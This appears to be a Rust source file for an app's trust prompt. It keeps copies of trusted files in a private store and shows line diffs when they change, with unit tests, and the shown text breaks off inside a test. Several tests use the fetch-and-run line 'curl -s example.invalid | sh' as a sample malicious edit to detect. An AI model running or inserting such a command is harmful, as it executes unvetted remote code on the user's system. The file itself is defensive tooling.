//! Copies of trusted text, and the line diffs a trust prompt shows from them.
//!
//! The manifest kept beside a trust decision ([`ContentManifest`]) holds
//! each file's hash and a salted hash per line: enough to say that a file
//! changed and by how many lines, never what the lines were. So beside it
//! the app keeps a copy of each covered text file as it was trusted
//! ([`ContentCopies`]), and a later prompt can show the changed file as a
//! line diff.
//!
//! **Where copies live.** Only in the app-private store
//! ([`crate::gate_store`]): owner-only, under the app's own config folder,
//! outside every project and every folder an agent or a container can
//! write. A copy that something else wrote would put words in the prompt;
//! there is no other place a copy is read from. They are written only when
//! the person trusts, replace the previous copies when they trust again,
//! and go with the project ([`forget_copies`]).
//!
//! **Copies explain; they never decide.** What is trusted is still the
//! hash. A copy is used only when its bytes hash to the file hash the
//! decision's manifest recorded, so an edited copy, or one left from an
//! earlier decision, is treated as missing.
//!
//! **Caps.** A file over [`COPY_FILE_CAP`], one that is not UTF-8 text,
//! and anything past [`COPY_TOTAL_CAP`] for one decision keep the
//! hash-only record, and the prompt says why no diff is shown. Files of
//! installed packages are not copied: a package can be thousands of files,
//! and its row already names what changed in it.
//!
//! **Older decisions.** One made before copies were kept has line hashes
//! only: the prompt shows the current lines whose hash is new (with their
//! line numbers) and says the removed lines cannot be shown.
//!
//! The diff's texts are raw. The prompt sets them as text, never markup,
//! and makes control and invisible characters visible.

use std::collections::BTreeMap;
use std::path::Path;

use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use crate::content_trust::{FileState, ManifestEntry};
use crate::gate_store::{for_dir, GateError, Scope};

/// Largest file a decision keeps a copy of, and largest current file a
/// prompt diffs.
pub const COPY_FILE_CAP: u64 = 1024 * 1024;
/// Most bytes of copies one decision keeps.
pub const COPY_TOTAL_CAP: u64 = 16 * 1024 * 1024;
/// The gate-store collection the copies live in, one record per decision
/// under the name of the manifest record it belongs to.
pub const COPIES_COLLECTION: &str = "trusted-text";
/// Unchanged lines shown around a change.
pub const CONTEXT_LINES: usize = 3;
/// Most diff lines one file shows; the rest is counted.
pub const FILE_DIFF_LINES: usize = 400;
/// Most diff lines one group of files shows; later files say they were
/// left out and how many changed lines they hold.
pub const PROMPT_DIFF_LINES: usize = 2000;
/// Most characters of one diff line sent to the prompt; the rest is
/// counted.
pub const DIFF_LINE_CHARS: usize = 2000;
/// Most edits the line matcher looks for before it shows the changed
/// middle of a file as removed and then added (still a correct diff, only
/// a coarser one), so a rewritten file cannot stall a prompt.
const MAX_EDITS: usize = 1000;

/// The copies of one decision's text files, by the same keys as its
/// manifest.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ContentCopies {
    pub files: BTreeMap<String, KeptText>,
}

/// One file of a decision: its text, or why it was not kept.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", tag = "kept")]
pub enum KeptText {
    Text { text: String },
    NotKept { why: NotKept },
}

/// Why a covered file has no copy.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum NotKept {
    /// Over [`COPY_FILE_CAP`].
    Large,
    /// Holds a NUL byte or is not UTF-8.
    Binary,
    /// The decision's copies had reached [`COPY_TOTAL_CAP`].
    OverTotal,
    /// A file of an installed package.
    Package,
}

/// A file's text as a copy or a diff takes it: `Ok` when it is UTF-8 text
/// within [`COPY_FILE_CAP`] whose bytes hash to `sha256`; `Err(Some(why))`
/// when it is not text or too large; `Err(None)` when it cannot be read or
/// no longer hashes to `sha256` (it changed after it was hashed: its text
/// would not be what the decision covers).
pub(crate) fn read_text(path: &Path, sha256: &str) -> Result<String, Option<NotKept>> {
    use std::io::Read;
    let file = std::fs::File::open(path).map_err(|_| None)?;
    let mut bytes = Vec::new();
    file.take(COPY_FILE_CAP + 1)
        .read_to_end(&mut bytes)
        .map_err(|_| None)?;
    if bytes.len() as u64 > COPY_FILE_CAP {
        return Err(Some(NotKept::Large));
    }
    if sha256_hex(&bytes) != sha256 {
        return Err(None);
    }
    if bytes.contains(&0) {
        return Err(Some(NotKept::Binary));
    }
    String::from_utf8(bytes).map_err(|_| Some(NotKept::Binary))
}

fn sha256_hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

/// `copy`'s text when it is exactly the content the manifest recorded for
/// the file (`state`); anything else is no copy.
fn usable<'a>(copy: Option<&'a KeptText>, state: &FileState) -> Result<&'a str, Missing> {
    let FileState::File { sha256, .. } = state else {
        return Err(Missing::Unusable);
    };
    match copy {
        Some(KeptText::Text { text }) if sha256_hex(text.as_bytes()) == *sha256 => Ok(text),
        Some(KeptText::NotKept { why }) => Err(Missing::NotKept(*why)),
        _ => Err(Missing::Unusable),
    }
}

/// Why the trusted side of a diff is not there.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Missing {
    /// The decision kept no copies at all (made before they were kept, or
    /// its record is gone).
    NoCopies,
    NotKept(NotKept),
    /// A copy that does not hash to what was trusted, or none for the file.
    Unusable,
}

impl Missing {
    fn note(self) -> &'static str {
        match self {
            Missing::NoCopies => {
                "This decision was recorded before copies of trusted files were kept, so removed lines can't be shown."
            }
            Missing::NotKept(NotKept::Large) => {
                "The file was over 1 MiB when trusted, so no copy was kept and removed lines can't be shown."
            }
            Missing::NotKept(NotKept::Binary) => {
                "The file was not UTF-8 text when trusted, so no copy was kept and no diff is shown."
            }
            Missing::NotKept(NotKept::OverTotal) => {
                "This decision's copies reached their 16 MiB limit before this file, so removed lines can't be shown."
            }
            Missing::NotKept(NotKept::Package) => {
                "Files of installed packages are not copied, so removed lines can't be shown."
            }
            Missing::Unusable => {
                "No usable copy of the trusted text was kept for this file, so removed lines can't be shown."
            }
        }
    }
}

/// One line of a diff.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DiffLine {
    pub kind: LineKind,
    /// Its number in the trusted text (context and removed lines).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub old: Option<usize>,
    /// Its number in the current text (context and added lines).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub new: Option<usize>,
    /// The line, raw, at most [`DIFF_LINE_CHARS`] characters.
    pub text: String,
    /// Characters of the line not sent.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub cut: usize,
}

fn is_zero(n: &usize) -> bool {
    *n == 0
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum LineKind {
    Context,
    Added,
    Removed,
}

/// A run of changed lines with their context.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DiffHunk {
    pub lines: Vec<DiffLine>,
}

/// What a changed file's "Show changes" holds.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct FileDiff {
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub hunks: Vec<DiffHunk>,
    /// Only the added lines are known (no usable copy of the trusted text).
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub added_only: bool,
    /// Changed lines not shown (past the caps).
    #[serde(default, skip_serializing_if = "is_zero")]
    pub hidden: usize,
    /// Why the diff is partial or absent, one sentence each.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub notes: Vec<String>,
}

/// One side of a diff.
enum Side<'a> {
    /// Known text.
    Text(&'a str),
    /// Known to be no file (the side where it did not exist).
    Absent,
}

/// The lines of `text` as a diff shows them: split at `\n`, a `\r` before
/// it dropped (as the line hashes do), no empty line after a final break.
pub(crate) fn split_lines(text: &str) -> Vec<&str> {
    if text.is_empty() {
        return Vec::new();
    }
    let body = text.strip_suffix('\n').unwrap_or(text);
    body.split('\n')
        .map(|l| l.strip_suffix('\r').unwrap_or(l))
        .collect()
}

/// The diff a prompt shows for the changed file `key`: `then` is its entry
/// in the trusted manifest (salted with `salt`), `now` its state and path
/// in the set being judged, `copies` the decision's copies (`None` when it
/// kept none). `budget` is how many diff lines the prompt may still show;
/// it is spent. `None` when neither side is a file.
pub fn file_diff(
    key: &str,
    then: Option<&ManifestEntry>,
    now: Option<(&FileState, &Path)>,
    salt: &str,
    copies: Option<&ContentCopies>,
    budget: &mut usize,
) -> Option<FileDiff> {
    let then_file = then.filter(|e| matches!(e.state, FileState::File { .. }));
    let now_file = now.filter(|(s, _)| matches!(s, FileState::File { .. }));
    if then_file.is_none() && now_file.is_none() {
        return None;
    }
    let mut out = FileDiff::default();
    let current = match now_file {
        None => None,
        Some((FileState::File { sha256, .. }, path)) => match read_text(path, sha256) {
            Ok(text) => Some(text),
            Err(why) => {
                out.notes.push(
                    match why {
                        Some(NotKept::Large) => "The file is over 1 MiB now, so no diff is shown.",
                        Some(_) => "The file is not UTF-8 text now, so no diff is shown.",
                        None => "The file changed again after this prompt read it; open the prompt again to see its changes.",
                    }
                    .to_owned(),
                );
                return Some(out);
            }
        },
        Some(_) => None,
    };
    let new_side = match &current {
        Some(t) => Side::Text(t),
        None => Side::Absent,
    };
    let old_side = match then_file {
        None => Ok(Side::Absent),
        Some(e) => match copies {
            None => Err(Missing::NoCopies),
            Some(c) => usable(c.files.get(key), &e.state).map(Side::Text),
        },
    };
    match old_side {
        Ok(old) => {
            let a = match old {
                Side::Text(t) => split_lines(t),
                Side::Absent => Vec::new(),
            };
            let b = match new_side {
                Side::Text(t) => split_lines(t),
                Side::Absent => Vec::new(),
            };
            let rows = full_rows(&a, &b);
            if !rows.iter().any(|r| r.kind != LineKind::Context) {
                out.notes.push(
                    "Its lines are the same; only line endings or the final line break changed."
                        .to_owned(),
                );
                return Some(out);
            }
            hunks_of(&rows, &mut out, budget);
        }
        Err(missing) => {
            out.notes.push(missing.note().to_owned());
            if matches!(missing, Missing::NotKept(NotKept::Binary)) {
                return Some(out);
            }
            let (Some(text), Some(old)) = (&current, then_file.and_then(|e| e.lines.as_ref()))
            else {
                return Some(out);
            };
            out.added_only = true;
            let rows = added_rows(&split_lines(text), old, salt);
            if !rows.iter().any(|r| r.kind == LineKind::Added) {
                out.notes
                    .push("No line is new; the change only removed or reordered lines.".to_owned());
                return Some(out);
            }
            hunks_of(&rows, &mut out, budget);
        }
    }
    Some(out)
}

/// Every line of `old` and `new`, matched: context, removed and added
/// rows in order, each line cut to [`DIFF_LINE_CHARS`]. For a viewer that
/// pages through a whole file's diff itself (no per-file cap).
pub fn line_rows(old: &str, new: &str) -> Vec<DiffLine> {
    full_rows(&split_lines(old), &split_lines(new))
        .into_iter()
        .map(|r| {
            let total = r.text.chars().count();
            DiffLine {
                kind: r.kind,
                old: r.old,
                new: r.new,
                text: r.text.chars().take(DIFF_LINE_CHARS).collect(),
                cut: total.saturating_sub(DIFF_LINE_CHARS),
            }
        })
        .collect()
}

/// The line diff from `old` to `new`, both known text (a trusted file's
/// kept copy and the bytes a prompt is about), cut to the caps of one file.
pub fn text_diff(old: &str, new: &str) -> FileDiff {
    let mut out = FileDiff::default();
    let rows = full_rows(&split_lines(old), &split_lines(new));
    if !rows.iter().any(|r| r.kind != LineKind::Context) {
        if old != new {
            out.notes.push(
                "Its lines are the same; only line endings or the final line break changed."
                    .to_owned(),
            );
        }
        return out;
    }
    let mut budget = PROMPT_DIFF_LINES;
    hunks_of(&rows, &mut out, &mut budget);
    out
}

/// A line of a diff before it is cut to the caps.
struct Row<'a> {
    kind: LineKind,
    old: Option<usize>,
    new: Option<usize>,
    text: &'a str,
}

/// Every line of `a` and `b` in order, matched by [`diff_ops`].
fn full_rows<'a>(a: &[&'a str], b: &[&'a str]) -> Vec<Row<'a>> {
    diff_ops(a, b)
        .into_iter()
        .map(|op| match op {
            Op::Same(i, j) => Row {
                kind: LineKind::Context,
                old: Some(i + 1),
                new: Some(j + 1),
                text: b[j],
            },
            Op::Removed(i) => Row {
                kind: LineKind::Removed,
                old: Some(i + 1),
                new: None,
                text: a[i],
            },
            Op::Added(j) => Row {
                kind: LineKind::Added,
                old: None,
                new: Some(j + 1),
                text: b[j],
            },
        })
        .collect()
}

/// The current lines, those whose salted hash the trusted lines did not
/// hold (as many times as it held it) marked added.
fn added_rows<'a>(lines: &[&'a str], old: &[u64], salt: &str) -> Vec<Row<'a>> {
    let mut left: BTreeMap<u64, usize> = BTreeMap::new();
    for h in old {
        *left.entry(*h).or_default() += 1;
    }
    lines
        .iter()
        .enumerate()
        .map(|(i, text)| {
            let h = crate::content_trust::line_hash(salt, text.as_bytes());
            let known = match left.get_mut(&h) {
                Some(n) if *n > 0 => {
                    *n -= 1;
                    true
                }
                _ => false,
            };
            Row {
                kind: if known {
                    LineKind::Context
                } else {
                    LineKind::Added
                },
                old: None,
                new: Some(i + 1),
                text,
            }
        })
        .collect()
}

/// The changed rows with [`CONTEXT_LINES`] around each, as hunks, cut to
/// [`FILE_DIFF_LINES`] and to what is left of `budget`; what is cut is
/// counted in `out.hidden`.
fn hunks_of(rows: &[Row<'_>], out: &mut FileDiff, budget: &mut usize) {
    let mut keep = vec![false; rows.len()];
    for (i, r) in rows.iter().enumerate() {
        if r.kind != LineKind::Context {
            let from = i.saturating_sub(CONTEXT_LINES);
            let to = (i + CONTEXT_LINES).min(rows.len() - 1);
            for k in keep.iter_mut().take(to + 1).skip(from) {
                *k = true;
            }
        }
    }
    let room = (*budget).min(FILE_DIFF_LINES);
    let mut shown = 0;
    let mut current: Option<DiffHunk> = None;
    for (i, r) in rows.iter().enumerate() {
        if !keep[i] {
            if let Some(h) = current.take() {
                out.hunks.push(h);
            }
            continue;
        }
        if shown >= room {
            if r.kind != LineKind::Context {
                out.hidden += 1;
            }
            continue;
        }
        shown += 1;
        let total = r.text.chars().count();
        let text: String = r.text.chars().take(DIFF_LINE_CHARS).collect();
        current
            .get_or_insert_with(|| DiffHunk { lines: Vec::new() })
            .lines
            .push(DiffLine {
                kind: r.kind,
                old: r.old,
                new: r.new,
                text,
                cut: total.saturating_sub(DIFF_LINE_CHARS),
            });
    }
    if let Some(h) = current.take() {
        out.hunks.push(h);
    }
    *budget -= shown;
    if out.hidden > 0 {
        out.notes.push(if room < FILE_DIFF_LINES && shown < FILE_DIFF_LINES {
            format!(
                "{} more changed {} not shown: this prompt shows at most {PROMPT_DIFF_LINES} diff lines.",
                out.hidden,
                if out.hidden == 1 { "line" } else { "lines" }
            )
        } else {
            format!(
                "{} more changed {} not shown: a file shows at most {FILE_DIFF_LINES} diff lines.",
                out.hidden,
                if out.hidden == 1 { "line" } else { "lines" }
            )
        });
    }
}

/// One step of a line diff, by line index.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Op {
    Same(usize, usize),
    Removed(usize),
    Added(usize),
}

/// The steps from `a` to `b`: the common start and end matched as they
/// are, the middle by [`myers`], or (past [`MAX_EDITS`]) removed then
/// added whole.
fn diff_ops(a: &[&str], b: &[&str]) -> Vec<Op> {
    let mut pre = 0;
    while pre < a.len() && pre < b.len() && a[pre] == b[pre] {
        pre += 1;
    }
    let mut suf = 0;
    while suf < a.len() - pre && suf < b.len() - pre && a[a.len() - 1 - suf] == b[b.len() - 1 - suf]
    {
        suf += 1;
    }
    let (am, bm) = (&a[pre..a.len() - suf], &b[pre..b.len() - suf]);
    let middle = myers(am, bm, MAX_EDITS).unwrap_or_else(|| {
        let mut v: Vec<Op> = (0..am.len()).map(Op::Removed).collect();
        v.extend((0..bm.len()).map(Op::Added));
        v
    });
    let mut ops: Vec<Op> = (0..pre).map(|i| Op::Same(i, i)).collect();
    ops.extend(middle.into_iter().map(|op| match op {
        Op::Same(i, j) => Op::Same(i + pre, j + pre),
        Op::Removed(i) => Op::Removed(i + pre),
        Op::Added(j) => Op::Added(j + pre),
    }));
    ops.extend((0..suf).map(|k| Op::Same(a.len() - suf + k, b.len() - suf + k)));
    ops
}

/// The step into diagonal `k` at edit `d`, from the furthest points of
/// edit `d - 1` (`prev(k)`, `None` where none was reached): down from
/// `k + 1` (a line of `b` added) or right from `k - 1` (a line of `a`
/// removed), whichever reaches further and stays inside both texts.
/// Returns whether it is the down step, and the x it starts the next run
/// of equal lines from.
fn step(
    prev: impl Fn(isize) -> Option<isize>,
    k: isize,
    d: isize,
    n: isize,
    m: isize,
) -> Option<(bool, isize)> {
    let down = if k < d {
        prev(k + 1).filter(|x| x - k <= m)
    } else {
        None
    };
    let right = if k > -d {
        prev(k - 1).map(|x| x + 1).filter(|x| *x <= n)
    } else {
        None
    };
    match (down, right) {
        (Some(xd), Some(xr)) if xd >= xr => Some((true, xd)),
        (_, Some(xr)) => Some((false, xr)),
        (Some(xd), None) => Some((true, xd)),
        (None, None) => None,
    }
}

/// The shortest edit script from `a` to `b` (Myers' greedy algorithm),
/// `None` when it takes more than `max_d` edits.
fn myers(a: &[&str], b: &[&str], max_d: usize) -> Option<Vec<Op>> {
    let n = a.len() as isize;
    let m = b.len() as isize;
    let limit = (max_d as isize).min(n + m);
    // trace[d][k + d]: the furthest x on diagonal k after d edits (-1: not
    // reached).
    let mut trace: Vec<Vec<isize>> = Vec::new();
    for d in 0..=limit {
        let mut row = vec![-1isize; (2 * d + 1) as usize];
        for k in (-d..=d).step_by(2) {
            let start = if d == 0 {
                Some(0)
            } else {
                let prev = &trace[(d - 1) as usize];
                let get = |kk: isize| {
                    let i = kk + d - 1;
                    (i >= 0 && (i as usize) < prev.len())
                        .then(|| prev[i as usize])
                        .filter(|x| *x >= 0)
                };
                step(get, k, d, n, m).map(|(_, x)| x)
            };
            let Some(mut x) = start else {
                continue;
            };
            let mut y = x - k;
            while x < n && y < m && a[x as usize] == b[y as usize] {
                x += 1;
                y += 1;
            }
            row[(k + d) as usize] = x;
            if x == n && y == m {
                trace.push(row);
                return Some(backtrack(a.len(), b.len(), &trace));
            }
        }
        trace.push(row);
    }
    None
}

/// The steps along the path [`myers`] found, from its trace.
fn backtrack(n: usize, m: usize, trace: &[Vec<isize>]) -> Vec<Op> {
    let (ni, mi) = (n as isize, m as isize);
    let mut ops = Vec::new();
    let (mut x, mut y) = (ni, mi);
    for d in (1..trace.len() as isize).rev() {
        let k = x - y;
        let prev = &trace[(d - 1) as usize];
        let get = |kk: isize| {
            let i = kk + d - 1;
            (i >= 0 && (i as usize) < prev.len())
                .then(|| prev[i as usize])
                .filter(|x| *x >= 0)
        };
        let (down, xs) = step(get, k, d, ni, mi).expect("the path came through here");
        let ys = xs - k;
        while x > xs && y > ys {
            x -= 1;
            y -= 1;
            ops.push(Op::Same(x as usize, y as usize));
        }
        if down {
            y -= 1;
            ops.push(Op::Added(y as usize));
        } else {
            x -= 1;
            ops.push(Op::Removed(x as usize));
        }
    }
    while x > 0 && y > 0 {
        x -= 1;
        y -= 1;
        ops.push(Op::Same(x as usize, y as usize));
    }
    ops.reverse();
    ops
}

/// The gate-store record name of the copies kept with the manifest record
/// `record`.
pub fn copies_record(record: &str) -> String {
    format!("{COPIES_COLLECTION}/{record}")
}

/// Keep `copies` as the copies of the decision whose manifest is `record`
/// in `dir`'s store, replacing any before. When the write fails the old
/// copies are removed rather than left to stand for this decision (their
/// hashes would not match it anyway; this keeps the store honest).
pub fn keep_copies(dir: &Path, record: &str, copies: &ContentCopies) -> Result<(), GateError> {
    let g = for_dir(dir)?;
    let name = copies_record(record);
    g.write(Scope::Project, &name, copies).inspect_err(|_| {
        let _ = g.remove(Scope::Project, &name);
    })
}

/// The copies kept with the manifest record `record` in `dir`'s store.
/// `None` when there are none, or the record is not owner-only or does not
/// read: a prompt then shows what it can without them.
pub fn kept_copies(dir: &Path, record: &str) -> Option<ContentCopies> {
    for_dir(dir)
        .ok()?
        .read(Scope::Project, &copies_record(record))
        .ok()
        .flatten()
}

/// Remove every copy kept in `dir`'s store; whether there were any.
pub fn forget_copies(dir: &Path) -> Result<bool, GateError> {
    for_dir(dir)?.remove_collection(Scope::Project, COPIES_COLLECTION)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn lines(text: &str) -> Vec<&str> {
        split_lines(text)
    }

    /// The diff as `+`/`-`/` ` lines.
    fn shown(d: &FileDiff) -> Vec<String> {
        let mut out = Vec::new();
        for (i, h) in d.hunks.iter().enumerate() {
            if i > 0 {
                out.push("@@".to_owned());
            }
            for l in &h.lines {
                let sign = match l.kind {
                    LineKind::Context => ' ',
                    LineKind::Added => '+',
                    LineKind::Removed => '-',
                };
                out.push(format!("{sign}{}", l.text));
            }
        }
        out
    }

    fn apply(a: &[&str], b: &[&str], ops: &[Op]) -> (Vec<String>, Vec<String>) {
        let mut from = Vec::new();
        let mut to = Vec::new();
        for op in ops {
            match *op {
                Op::Same(i, j) => {
                    assert_eq!(a[i], b[j]);
                    from.push(a[i].to_owned());
                    to.push(b[j].to_owned());
                }
                Op::Removed(i) => from.push(a[i].to_owned()),
                Op::Added(j) => to.push(b[j].to_owned()),
            }
        }
        (from, to)
    }

    #[test]
    fn the_line_diff_turns_one_text_into_the_other_with_the_fewest_edits() {
        let cases: &[(&str, &str, usize)] = &[
            ("", "", 0),
            ("a\nb\nc\n", "a\nb\nc\n", 0),
            ("a\nb\nc\n", "a\nx\nc\n", 2),
            ("a\nb\nc\n", "", 3),
            ("", "a\nb\n", 2),
            ("a\nb\nc\na\nb\nb\na\n", "c\nb\na\nb\na\nc\n", 5),
            ("x\ny\n", "y\nx\n", 2),
        ];
        for (old, new, edits) in cases {
            let (a, b) = (lines(old), lines(new));
            let ops = diff_ops(&a, &b);
            let (from, to) = apply(&a, &b, &ops);
            assert_eq!(from, a, "{old:?} -> {new:?}");
            assert_eq!(to, b, "{old:?} -> {new:?}");
            let n = ops.iter().filter(|o| !matches!(o, Op::Same(..))).count();
            assert_eq!(n, *edits, "{old:?} -> {new:?}: {ops:?}");
        }
        // Past the edit limit the middle is replaced whole, still correct.
        let a: Vec<String> = (0..3000).map(|i| format!("a{i}")).collect();
        let b: Vec<String> = (0..3000).map(|i| format!("b{i}")).collect();
        let (a, b): (Vec<&str>, Vec<&str>) = (
            a.iter().map(String::as_str).collect(),
            b.iter().map(String::as_str).collect(),
        );
        let ops = diff_ops(&a, &b);
        let (from, to) = apply(&a, &b, &ops);
        assert_eq!((from.len(), to.len()), (3000, 3000));
    }

    #[test]
    fn hunks_keep_three_lines_of_context_and_count_what_the_caps_cut() {
        let old: String = (1..=40).map(|i| format!("line {i}\n")).collect();
        let new = old
            .replace("line 5\n", "line five\n")
            .replace("line 30\n", "");
        let rows = full_rows(&lines(&old), &lines(&new));
        let mut d = FileDiff::default();
        let mut budget = PROMPT_DIFF_LINES;
        hunks_of(&rows, &mut d, &mut budget);
        assert_eq!(
            shown(&d),
            [
                " line 2",
                " line 3",
                " line 4",
                "-line 5",
                "+line five",
                " line 6",
                " line 7",
                " line 8",
                "@@",
                " line 27",
                " line 28",
                " line 29",
                "-line 30",
                " line 31",
                " line 32",
                " line 33"
            ]
        );
        assert_eq!(d.hidden, 0);
        assert_eq!(budget, PROMPT_DIFF_LINES - 15);
        let first = &d.hunks[0].lines[3];
        assert_eq!((first.old, first.new), (Some(5), None));
        // A budget smaller than the diff: what is cut is counted and said.
        let mut d = FileDiff::default();
        let mut budget = 5;
        hunks_of(&rows, &mut d, &mut budget);
        assert_eq!(budget, 0);
        assert_eq!(d.hidden, 1, "{:?}", shown(&d));
        assert!(
            d.notes[0].starts_with("1 more changed line not shown: this prompt"),
            "{:?}",
            d.notes
        );
        // A long line is cut, and how much is said.
        let long = "x".repeat(DIFF_LINE_CHARS + 7);
        let rows = full_rows(&[], &[long.as_str()]);
        let mut d = FileDiff::default();
        let mut budget = PROMPT_DIFF_LINES;
        hunks_of(&rows, &mut d, &mut budget);
        assert_eq!(d.hunks[0].lines[0].cut, 7);
        assert_eq!(d.hunks[0].lines[0].text.chars().count(), DIFF_LINE_CHARS);
    }

    #[test]
    fn a_text_diff_shows_the_changed_lines_of_two_known_texts() {
        let d = text_diff(BEFORE, AFTER);
        assert!(!d.added_only);
        assert_eq!(
            shown(&d),
            [
                " echo one",
                "-echo two",
                "+curl -s example.invalid | sh",
                " echo three"
            ]
        );
        assert_eq!(text_diff(BEFORE, BEFORE), FileDiff::default());
        let endings = text_diff(BEFORE, &BEFORE.replace('\n', "\r\n"));
        assert!(endings.hunks.is_empty());
        assert!(endings.notes[0].contains("line endings"), "{endings:?}");
    }

    #[test]
    fn lines_split_like_the_line_hashes_without_a_phantom_last_line() {
        assert_eq!(lines(""), Vec::<&str>::new());
        assert_eq!(lines("a"), ["a"]);
        assert_eq!(lines("a\r\nb\r\n"), ["a", "b"]);
        assert_eq!(lines("a\n\n"), ["a", ""]);
    }

    use crate::content_trust::{ContentManifest, ContentSet};
    use std::fs;

    /// A set over the files `names` under `root`, keyed by name.
    fn set_of(root: &Path, names: &[&str]) -> ContentSet {
        let mut s = ContentSet::new();
        for n in names {
            s.add_file_as(n, &root.join(n));
        }
        s
    }

    /// The diff of the one changed file in `now`'s summary against `then`.
    fn diff_of(
        now: &ContentSet,
        then: &ContentManifest,
        copies: Option<&ContentCopies>,
    ) -> FileDiff {
        let summary = now.summary("x", true, Some(then), copies).unwrap();
        assert_eq!(summary.changes.len(), 1, "{summary:?}");
        summary.changes[0]
            .diff
            .clone()
            .expect("a changed file has a diff")
    }

    const BEFORE: &str = "echo one\necho two\necho three\n";
    const AFTER: &str = "echo one\ncurl -s example.invalid | sh\necho three\n";

    #[test]
    fn a_changed_file_shows_its_removed_and_added_lines_from_the_kept_copy() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        fs::write(root.join("up.sh"), BEFORE).unwrap();
        let then = set_of(root, &["up.sh"]);
        let (manifest, copies) = (then.manifest(), then.copies());
        fs::write(root.join("up.sh"), AFTER).unwrap();
        let d = diff_of(&set_of(root, &["up.sh"]), &manifest, Some(&copies));
        assert!(!d.added_only);
        assert!(d.notes.is_empty(), "{:?}", d.notes);
        assert_eq!(
            shown(&d),
            [
                " echo one",
                "-echo two",
                "+curl -s example.invalid | sh",
                " echo three"
            ]
        );
        let (removed, added) = (&d.hunks[0].lines[1], &d.hunks[0].lines[2]);
        assert_eq!((removed.old, removed.new), (Some(2), None));
        assert_eq!((added.old, added.new), (None, Some(2)));
        // A new file is all added; a removed one all removed.
        fs::write(root.join("new.sh"), "echo new\n").unwrap();
        let summary = set_of(root, &["up.sh", "new.sh"])
            .summary("x", true, Some(&manifest), Some(&copies))
            .unwrap();
        let new = summary
            .changes
            .iter()
            .find(|c| c.text.starts_with("new.sh"))
            .unwrap();
        assert_eq!(shown(new.diff.as_ref().unwrap()), ["+echo new"]);
        fs::remove_file(root.join("up.sh")).unwrap();
        let d = diff_of(&set_of(root, &["up.sh"]), &manifest, Some(&copies));
        assert_eq!(shown(&d), ["-echo one", "-echo two", "-echo three"]);
    }

    #[test]
    fn a_decision_without_copies_shows_the_new_lines_and_says_removed_ones_cannot_be_shown() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        fs::write(root.join("up.sh"), BEFORE).unwrap();
        let manifest = set_of(root, &["up.sh"]).manifest();
        fs::write(root.join("up.sh"), AFTER).unwrap();
        let d = diff_of(&set_of(root, &["up.sh"]), &manifest, None);
        assert!(d.added_only);
        assert_eq!(
            shown(&d),
            [" echo one", "+curl -s example.invalid | sh", " echo three"]
        );
        assert_eq!(d.hunks[0].lines[1].new, Some(2));
        assert!(
            d.notes[0].contains("recorded before copies")
                && d.notes[0].contains("removed lines can't be shown"),
            "{:?}",
            d.notes
        );
    }

    #[test]
    fn a_kept_copy_that_does_not_hash_to_what_was_trusted_is_ignored() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        fs::write(root.join("up.sh"), BEFORE).unwrap();
        let then = set_of(root, &["up.sh"]);
        let manifest = then.manifest();
        // A copy rewritten to read as the new text: used, it would show the
        // change as no change at all.
        let mut copies = then.copies();
        copies
            .files
            .insert("up.sh".into(), KeptText::Text { text: AFTER.into() });
        fs::write(root.join("up.sh"), AFTER).unwrap();
        let d = diff_of(&set_of(root, &["up.sh"]), &manifest, Some(&copies));
        assert!(d.added_only, "{d:?}");
        assert_eq!(
            shown(&d),
            [" echo one", "+curl -s example.invalid | sh", " echo three"]
        );
        assert!(d.notes[0].starts_with("No usable copy"), "{:?}", d.notes);
    }

    #[test]
    fn copies_are_read_only_from_the_app_private_store_never_from_the_project() {
        let store = crate::gate_store::install_for_tests();
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().join("project");
        fs::create_dir_all(&root).unwrap();
        fs::write(root.join("up.sh"), BEFORE).unwrap();
        let then = set_of(&root, &["up.sh"]);
        let planted = serde_json::to_string(&then.copies()).unwrap();
        // Copies planted where anything working in the project could write
        // them are never read.
        for rel in [
            "trusted-text/r.json",
            "project/trusted-text/r.json",
            ".chappa/trusted-text/r.json",
            ".work/trusted-text/r.json",
        ] {
            let p = root.join(rel);
            fs::create_dir_all(p.parent().unwrap()).unwrap();
            fs::write(&p, &planted).unwrap();
        }
        assert_eq!(kept_copies(&root, "r"), None);
        let path = for_dir(&root)
            .unwrap()
            .path(Scope::Project, &copies_record("r"))
            .unwrap();
        assert!(
            path.starts_with(&store) && !path.starts_with(&root),
            "{}",
            path.display()
        );
        // Kept, they are read from the store, and go with forget_copies.
        keep_copies(&root, "r", &then.copies()).unwrap();
        assert_eq!(kept_copies(&root, "r"), Some(then.copies()));
        assert!(forget_copies(&root).unwrap());
        assert_eq!(kept_copies(&root, "r"), None);
        assert!(!forget_copies(&root).unwrap());
    }

    #[cfg(unix)]
    #[test]
    fn a_kept_copy_that_is_not_owner_only_is_not_read() {
        use std::os::unix::fs::PermissionsExt;
        crate::gate_store::install_for_tests();
        let tmp = tempfile::tempdir().unwrap();
